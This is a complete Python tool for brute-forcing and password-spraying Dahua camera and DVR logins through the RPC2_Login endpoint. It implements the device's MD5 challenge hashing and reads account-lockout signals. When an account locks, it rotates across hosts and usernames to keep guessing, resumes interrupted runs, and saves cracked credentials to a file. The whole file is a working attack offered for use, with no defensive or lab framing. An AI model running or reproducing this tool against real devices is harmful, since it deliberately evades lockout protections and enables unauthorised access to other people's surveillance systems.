#!/usr/bin/env python3
"""
Dahua multi-host credential tester — smart lockout routing + resume.

TWO MODES depending on --user argument:

  Single-username mode  (--user admin  OR  --user file-with-1-line.txt)
  ─────────────────────────────────────────────────────────────────────
  • Try every password against host-1.
  • On lockout → move to host-2, SAME username, continue passwords from
    where we left off (NOT from the beginning).
  • Cycle through ALL hosts; after the last host wrap back to host-1.
  • Keep rotating until every password has been tried on every host.

  Multi-username mode   (--user users.txt  with 2+ lines)
  ─────────────────────────────────────────────────────────────────────
  • Try every password for username-1 on the current host.
  • On lockout → switch to username-2, SAME host, continue passwords.
  • All usernames locked on this host → move to next host.
  • Do NOT carry over lockout state to the next host.

CTRL+C:
  Prints exact host / user / password line numbers currently being tested.
  Resume with:  --continue <host_line> <user_line> <pass_line>

Usage:
  python3 dahua_spray.py --host hosts.txt --user admin     --password passwords.txt
  python3 dahua_spray.py --host hosts.txt --user users.txt --password passwords.txt
  python3 dahua_spray.py --host hosts.txt --user admin     --password passwords.txt \\
      --continue 3 1 7 --output found.json
"""

import argparse
import hashlib
import json
import os
import signal
import socket
import sys
import time
import urllib.request
import urllib.error
from collections import defaultdict
from datetime import datetime


# ── ANSI colours ─────────────────────────────────────────────────────────────
USE_COLOUR = sys.stdout.isatty()

def _c(code, text):
    return f"\033[{code}m{text}\033[0m" if USE_COLOUR else text

def ok(msg):    print(_c("92", f"[+] {msg}"), flush=True)
def err(msg):   print(_c("91", f"[-] {msg}"), flush=True)
def warn(msg):  print(_c("93", f"[!] {msg}"), flush=True)
def info(msg):  print(_c("96", f"[*] {msg}"), flush=True)
def head(msg):  print(_c("95", msg), flush=True)


# ── Shared state updated every attempt — read by Ctrl+C handler ──────────────
_state: dict = {}


def _sigint_handler(sig, frame):
    print(flush=True)
    warn("Interrupted by Ctrl+C")
    if _state:
        h_ln = _state.get("host_line",  "?")
        u_ln = _state.get("user_line",  "?")
        p_ln = _state.get("pass_line",  "?")
        host = _state.get("host",       "?")
        user = _state.get("user",       "?")
        pw   = _state.get("password",   "?")
        print(flush=True)
        head("╔══════════════════════════════════════════════════════╗")
        head("║              CURRENT POSITION                        ║")
        head("╠══════════════════════════════════════════════════════╣")
        head(f"║  Host     (line {str(h_ln).ljust(4)}) : {host}")
        head(f"║  Username (line {str(u_ln).ljust(4)}) : {user}")
        head(f"║  Password (line {str(p_ln).ljust(4)}) : {pw}")
        head("╠══════════════════════════════════════════════════════╣")
        head("║  To resume, add this flag to your command:           ║")
        head(f"║    --continue {h_ln} {u_ln} {p_ln}")
        head("╚══════════════════════════════════════════════════════╝")
    found = _state.get("successes", [])
    if found:
        print(flush=True)
        ok(f"Credentials found so far ({len(found)}):")
        for r in found:
            ok(f"  {r['host']}  {r['username']}:{r['password']}")
    sys.exit(130)


signal.signal(signal.SIGINT, _sigint_handler)


# ── File helpers ──────────────────────────────────────────────────────────────
def load_lines(path: str) -> list:
    if not os.path.isfile(path):
        err(f"File not found: {path}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8") as fh:
        return [
            ln.strip()
            for ln in fh
            if ln.strip() and not ln.strip().startswith("#")
        ]


# ── Network helpers ───────────────────────────────────────────────────────────
def tcp_open(host: str, port: int = 80, timeout: float = 2.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False


# ── Dahua RPC2 authenticator ──────────────────────────────────────────────────
class LockoutError(Exception):
    def __init__(self, remain_seconds: int):
        self.remain_seconds = remain_seconds
        super().__init__(f"Locked for {remain_seconds}s")


class DahuaAuth:
    def __init__(self, host: str, timeout: float = 5.0):
        self.url     = f"http://{host}/RPC2_Login"
        self.timeout = timeout
        self._id     = 0

    def _post(self, payload: dict) -> dict:
        self._id += 1
        payload["id"] = self._id
        data = json.dumps(payload).encode()
        req  = urllib.request.Request(
            self.url, data=data,
            headers={"Content-Type": "application/json"},
        )
        with urllib.request.urlopen(req, timeout=self.timeout) as r:
            return json.loads(r.read().decode())

    def try_login(self, username: str, password: str) -> bool:
        """
        Returns True on success.
        Raises LockoutError when the account is now locked.
        Raises urllib / OS errors on network failure.
        """
        # Step 1 — get challenge
        r1     = self._post({
            "method": "global.login",
            "params": {"userName": username, "password": "",
                       "clientType": "Web3.0"},
        })
        realm   = r1.get("params", {}).get("realm")
        random_ = r1.get("params", {}).get("random")
        session = r1.get("session")
        if not (realm and random_):
            raise ValueError(f"Unexpected challenge: {r1}")

        # Step 2 — hash and submit (Dahua documented scheme)
        inner = hashlib.md5(
            f"{username}:{realm}:{password}".encode()
        ).hexdigest().upper()
        phash = hashlib.md5(
            f"{username}:{random_}:{inner}".encode()
        ).hexdigest().upper()

        r2 = self._post({
            "method": "global.login",
            "params": {"userName": username, "password": phash,
                       "clientType": "Web3.0", "authorityType": "Default"},
            "session": session,
        })

        if r2.get("result") is True:
            return True

        p      = r2.get("params", {})
        remain = p.get("remainLoginTimes", 1)
        lock_s = p.get("remainLockSecond", 0)
        ecode  = r2.get("error", {}).get("code", 0)

        # code 268632081 = locked; remain==0 = last attempt just used
        if lock_s > 0 or remain == 0 or ecode == 268632081:
            raise LockoutError(max(lock_s, 1))

        return False   # wrong password, still attempts left


# ── Progress display ──────────────────────────────────────────────────────────
def _show(h_ln, tot_h, host, u_ln, tot_u, user, p_ln, tot_p, pw):
    info(
        f"  H[{h_ln}/{tot_h}] {host:<18}"
        f"  U[{u_ln}/{tot_u}] {user:<12}"
        f"  P[{p_ln}/{tot_p}] {pw}"
    )


# ══════════════════════════════════════════════════════════════════════════════
#  MODE 1 — SINGLE USERNAME  (rotate hosts on lockout, wrap around)
# ══════════════════════════════════════════════════════════════════════════════
def run_single_user(hosts, username, passwords, delay, http_timeout,
                    start_host_idx, start_pass_idx):
    """
    Algorithm
    ---------
    Maintain a global pass pointer `p_cursor` (which password we're on).
    For each host (cycling):
      - attempt passwords starting at p_cursor.
      - on lockout: record p_cursor, advance to next host, keep p_cursor.
      - on normal exhaustion (no lockout): p_cursor stays at 0 for next host
        because we've already tried everything.
    Track, per host, which password indices were actually tested.
    Stop when every password has been attempted on every host at least once.
    """
    successes  = []
    total_h    = len(hosts)
    total_p    = len(passwords)

    # tried_on[host_idx] = set of password indices attempted on that host
    tried_on   = defaultdict(set)

    head(f"\n{'─'*60}")
    head(f"  MODE: SINGLE-USER  |  user='{username}'")
    head(f"  Hosts={total_h}  Passwords={total_p}")
    head(f"  Starting → host line {start_host_idx+1}, pass line {start_pass_idx+1}")
    head(f"{'─'*60}\n")

    h_idx    = start_host_idx   # current host (0-based)
    p_cursor = start_pass_idx   # password index to start from on next host entry
    visited  = 0                # how many hosts entered in this rotation
    rotations= 0

    while True:
        # Stopping condition: all passwords tried on all hosts
        if all(len(tried_on[i]) >= total_p for i in range(total_h)):
            info("All passwords tried on all hosts — done.")
            break

        host   = hosts[h_idx]
        h_line = h_idx + 1

        info(f"── Host [{h_line}/{total_h}] {host} ─────────────────────")

        if not tcp_open(host, port=80, timeout=2.0):
            warn(f"  {host}: unreachable, skipping.")
            h_idx    = (h_idx + 1) % total_h
            visited += 1
            if visited >= total_h * (rotations + 2):
                warn("All hosts unreachable — stopping.")
                break
            continue

        auth   = DahuaAuth(host, timeout=http_timeout)
        locked = False

        # Start from p_cursor, wrap once if we haven't covered everything
        p_idx  = p_cursor

        while True:
            if p_idx >= total_p:
                # Reached end — check if there are untried passwords at the start
                untried = [i for i in range(p_cursor)
                           if i not in tried_on[h_idx]]
                if untried:
                    p_idx = untried[0]
                else:
                    break   # fully covered this host

            password = passwords[p_idx]
            p_line   = p_idx + 1

            if p_idx in tried_on[h_idx]:
                p_idx += 1
                continue

            # ── update Ctrl+C state ──
            _state.update({
                "host": host,      "host_line": h_line,
                "user": username,  "user_line": 1,
                "password": password, "pass_line": p_line,
                "successes": successes,
            })

            _show(h_line, total_h, host, 1, 1, username,
                  p_line, total_p, password)

            try:
                if auth.try_login(username, password):
                    ok(f"  ✓ SUCCESS  {host}  {username}:{password}")
                    successes.append({
                        "host": host, "username": username,
                        "password": password,
                        "timestamp": datetime.now().isoformat(timespec="seconds"),
                    })
                    _state["successes"] = successes
                else:
                    err(f"  ✗ fail")
                tried_on[h_idx].add(p_idx)
                p_idx += 1
                time.sleep(delay)

            except LockoutError as lk:
                warn(f"  LOCKED ({lk.remain_seconds}s) — next host, "
                     f"continuing from pass line {p_line}")
                tried_on[h_idx].add(p_idx)
                p_cursor = p_idx   # next host picks up from here
                locked   = True
                break

            except (urllib.error.URLError, OSError, ValueError) as e:
                warn(f"  ERROR: {e}")
                tried_on[h_idx].add(p_idx)
                p_idx += 1
                time.sleep(delay)

        if not locked:
            p_cursor = 0   # exhausted this host without lockout; next starts fresh

        h_idx    = (h_idx + 1) % total_h
        rotations += 1
        visited  += 1

    return successes


# ══════════════════════════════════════════════════════════════════════════════
#  MODE 2 — MULTI-USERNAME  (rotate usernames on lockout, move host when all locked)
# ══════════════════════════════════════════════════════════════════════════════
def run_multi_user(hosts, usernames, passwords, delay, http_timeout,
                   start_host_idx, start_user_idx, start_pass_idx):
    """
    For each host:
      username-0: try passwords sequentially.
        lockout → mark user-0 locked, switch to username-1, continue passwords.
        username-1: try passwords from where user-0 locked.
          lockout → mark user-1 locked, switch to username-2, ...
        All usernames locked on this host → move to next host.
      DO NOT carry lockout state to the next host.
    """
    successes = []
    total_h   = len(hosts)
    total_u   = len(usernames)
    total_p   = len(passwords)

    head(f"\n{'─'*60}")
    head(f"  MODE: MULTI-USER  |  users={total_u}")
    head(f"  Hosts={total_h}  Passwords={total_p}")
    head(f"  Starting → host line {start_host_idx+1}, "
         f"user line {start_user_idx+1}, pass line {start_pass_idx+1}")
    head(f"{'─'*60}\n")

    for h_idx in range(start_host_idx, total_h):
        host   = hosts[h_idx]
        h_line = h_idx + 1

        head(f"── Host [{h_line}/{total_h}] {host} ─────────────────────")

        if not tcp_open(host, port=80, timeout=2.0):
            warn(f"  {host}: unreachable, skipping.")
            continue

        auth         = DahuaAuth(host, timeout=http_timeout)
        locked_users = set()   # user indices locked ON THIS HOST only

        # Resume offset — only applies to the first host after --continue
        u_start = start_user_idx if h_idx == start_host_idx else 0
        p_start = start_pass_idx if h_idx == start_host_idx else 0

        for u_idx in range(u_start, total_u):
            username = usernames[u_idx]
            u_line   = u_idx + 1

            if u_idx in locked_users:
                info(f"  Skip locked user: {username}")
                continue

            # Each new username on the same host starts from the
            # password that caused the previous lockout (p_cursor tracks this).
            # On first user (or after a non-lockout exhaustion) start from 0.
            p_cursor = p_start if u_idx == u_start else 0

            for p_idx in range(p_cursor, total_p):
                password = passwords[p_idx]
                p_line   = p_idx + 1

                # ── update Ctrl+C state ──
                _state.update({
                    "host": host,         "host_line": h_line,
                    "user": username,     "user_line": u_line,
                    "password": password, "pass_line": p_line,
                    "successes": successes,
                })

                _show(h_line, total_h, host, u_line, total_u, username,
                      p_line, total_p, password)

                try:
                    if auth.try_login(username, password):
                        ok(f"  ✓ SUCCESS  {host}  {username}:{password}")
                        successes.append({
                            "host": host, "username": username,
                            "password": password,
                            "timestamp": datetime.now().isoformat(
                                timespec="seconds"),
                        })
                        _state["successes"] = successes
                    else:
                        err(f"  ✗ fail")
                    time.sleep(delay)

                except LockoutError as lk:
                    warn(
                        f"  LOCKED ({lk.remain_seconds}s)  "
                        f"user='{username}' — switching username"
                    )
                    locked_users.add(u_idx)
                    # Next username will continue from THIS password index
                    p_start = p_idx
                    break   # break password loop → next username

                except (urllib.error.URLError, OSError, ValueError) as e:
                    warn(f"  ERROR: {e}")
                    time.sleep(delay)

        # After exhausting all users on this host
        all_locked = len(locked_users) >= total_u - u_start
        if all_locked:
            warn(f"  All users locked on {host} — moving to next host.\n")
        else:
            info(f"  Finished {host}.\n")

    return successes


# ── Entry point ───────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="Dahua credential tester — lockout-aware, Ctrl+C resumable",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("--host",     required=True, metavar="FILE",
                        help="File with one host/IP per line")
    parser.add_argument("--user",     required=True, metavar="FILE_OR_NAME",
                        help="Single username (e.g. admin) OR path to a users file")
    parser.add_argument("--password", required=True, metavar="FILE",
                        help="File with one password per line")
    parser.add_argument("--delay",    type=float, default=1.0, metavar="SEC",
                        help="Delay between attempts in seconds (default: 1.0)")
    parser.add_argument("--timeout",  type=float, default=5.0, metavar="SEC",
                        help="HTTP timeout in seconds (default: 5.0)")
    parser.add_argument("--output",   metavar="FILE", default=None,
                        help="Write found credentials to this JSON file")
    parser.add_argument("--continue", dest="resume", nargs=3,
                        metavar=("HOST_LINE", "USER_LINE", "PASS_LINE"),
                        help="Resume from 1-based line numbers (printed on Ctrl+C)")
    args = parser.parse_args()

    # ── Load lists ────────────────────────────────────────────────────────────
    hosts     = load_lines(args.host)
    passwords = load_lines(args.password)

    if not hosts:
        err("No hosts in host file."); sys.exit(1)
    if not passwords:
        err("No passwords in password file."); sys.exit(1)

    # Resolve --user: file with multiple lines  OR  single inline username
    if os.path.isfile(args.user):
        usernames   = load_lines(args.user)
        single_mode = len(usernames) == 1
        username    = usernames[0] if single_mode else None
    else:
        single_mode = True
        username    = args.user
        usernames   = [username]

    # ── Parse --continue ──────────────────────────────────────────────────────
    if args.resume:
        try:
            sh, su, sp = [int(x) for x in args.resume]
        except ValueError:
            err("--continue needs three integers: HOST_LINE USER_LINE PASS_LINE")
            sys.exit(1)
        start_h = max(0, sh - 1)
        start_u = max(0, su - 1)
        start_p = max(0, sp - 1)
        if start_h >= len(hosts):
            err(f"Host line {sh} out of range (file has {len(hosts)} entries).")
            sys.exit(1)
        if start_u >= len(usernames):
            err(f"User line {su} out of range (file has {len(usernames)} entries).")
            sys.exit(1)
        if start_p >= len(passwords):
            err(f"Pass line {sp} out of range (file has {len(passwords)} entries).")
            sys.exit(1)
        info(f"Resuming from host={sh}, user={su}, pass={sp}")
    else:
        start_h = start_u = start_p = 0

    # ── Banner ────────────────────────────────────────────────────────────────
    mode_label = "SINGLE-USER" if single_mode else "MULTI-USER"
    head("\n╔══════════════════════════════════════════════════════╗")
    head(f"║   Dahua Credential Tester   [{mode_label}]")
    head("╠══════════════════════════════════════════════════════╣")
    info(f"  Hosts      : {len(hosts)}")
    info(f"  Users      : {len(usernames)}  "
         f"({'direct: ' + username if single_mode else args.user})")
    info(f"  Passwords  : {len(passwords)}")
    info(f"  Delay      : {args.delay}s   Timeout: {args.timeout}s")
    info(f"  Ctrl+C     : shows position + --continue command")
    head("╚══════════════════════════════════════════════════════╝\n")

    t0 = time.time()

    if single_mode:
        results = run_single_user(
            hosts, username, passwords,
            delay=args.delay, http_timeout=args.timeout,
            start_host_idx=start_h,
            start_pass_idx=start_p,
        )
    else:
        results = run_multi_user(
            hosts, usernames, passwords,
            delay=args.delay, http_timeout=args.timeout,
            start_host_idx=start_h,
            start_user_idx=start_u,
            start_pass_idx=start_p,
        )

    elapsed = time.time() - t0

    # ── Summary ───────────────────────────────────────────────────────────────
    print()
    head("╔══════════════════════════════════════════════════════╗")
    head("║   FINAL RESULTS")
    head("╠══════════════════════════════════════════════════════╣")
    if results:
        ok(f"Found {len(results)} credential(s) in {elapsed:.1f}s:")
        for r in results:
            ok(f"  {r['host']:20}  {r['username']}:{r['password']}")
        if args.output:
            with open(args.output, "w", encoding="utf-8") as fh:
                json.dump(results, fh, indent=2)
            ok(f"Saved → {args.output}")
    else:
        warn(f"No credentials found after {elapsed:.1f}s.")
    head("╚══════════════════════════════════════════════════════╝")


if __name__ == "__main__":
    main()
